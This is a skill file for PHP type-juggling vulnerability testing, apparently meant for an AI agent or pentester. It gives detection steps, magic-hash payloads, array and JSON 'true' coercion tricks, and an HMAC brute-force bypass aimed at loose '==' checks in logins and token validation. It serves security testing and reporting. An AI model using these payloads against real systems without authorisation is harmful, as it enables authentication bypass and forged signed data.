---
name: type-juggling
description: "PHP type juggling testing. Use when a loose comparison (==) checks an attacker-controlled value against a hash/token/secret (login, HMAC, API key, password check)."
metadata:
  user-invocable: "true"
---

# Type Juggling

## Shortcut
If PHP compares your input with `==`/`!=` (not `===`), exploit loose typing. Magic-hash: send a value whose hash is `0e[digits]` so it loose-equals another `0e...` hash (or `0`). Array trick: send the param as an array so `strcmp`/hash returns NULL. For HMAC/token checks, aim to make both sides evaluate to `0`.

## Detection
- Source review: `==`/`!=` comparing a request value to a hash/secret/token = candidate.
- Black-box: for a hash/token param, submit a known `0e`-magic value (`240610708`) or `param[]=` (array) and watch for an auth bypass.

- JSON body: send `true` in place of the text: `{"token":true}`. `true` equals every text that is not empty (and not "0"), in PHP 8 too. `in_array` and `switch` compare loosely as well.

## Payloads
Magic hashes (loose-equal because both -> `0e...` == 0):
```
md5("240610708")  == md5("QNKCDZO")    # both 0e...
sha1("aaroZmOk")  == sha1("aaK1STfY")
# submit one of these as the "secret"/token value when the stored one is also 0e-type
```
Common `== true`/`== 0` coercions to abuse:
```
"0e1234" == "0e9999"   -> true      # magic-hash collision
"abc"    == 0          -> true      (PHP < 8)
"secret" == true       -> true      # every PHP version
param[]=  (array)      -> strcmp()/md5() return NULL -> NULL == false (PHP < 8)
0 == "any-non-numeric-string"       -> true (PHP < 8)
```
HMAC bypass: if `hmac($data) == $sig` with controllable `$data`, brute a `$data` whose HMAC is `0e[0-9]+`, then send `sig=0`.

## Bypasses
- PHP 8: `"abc"==0` is false now, but `"0e1234"=="0"` and two `0e...` texts are still equal. `strcmp([])` and `md5([])` throw an error: a 500 after `param[]=` tells you PHP 8, not a bypass.
- `strcmp($a,$b)==0` with `a[]=` -> NULL==0 -> true (PHP < 8).

## Escalation & Impact
- Auth bypass / signature bypass -> log in or forge signed data without the secret -> ATO or integrity break.

## Proof
- The check passed with a value you could not know: logged in as your second test account, or a forged signature accepted. Show the request and the state after it.

## Do not report
- A 500 for an array. A 200 that still says "invalid". `===` or `hash_equals()` in the source.

## Tools
- [magic hash lists](https://github.com/spaze/hashes) (md5/sha1/sha256 `0e` values), Burp Repeater.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Type%20Juggling
- https://github.com/spaze/hashes
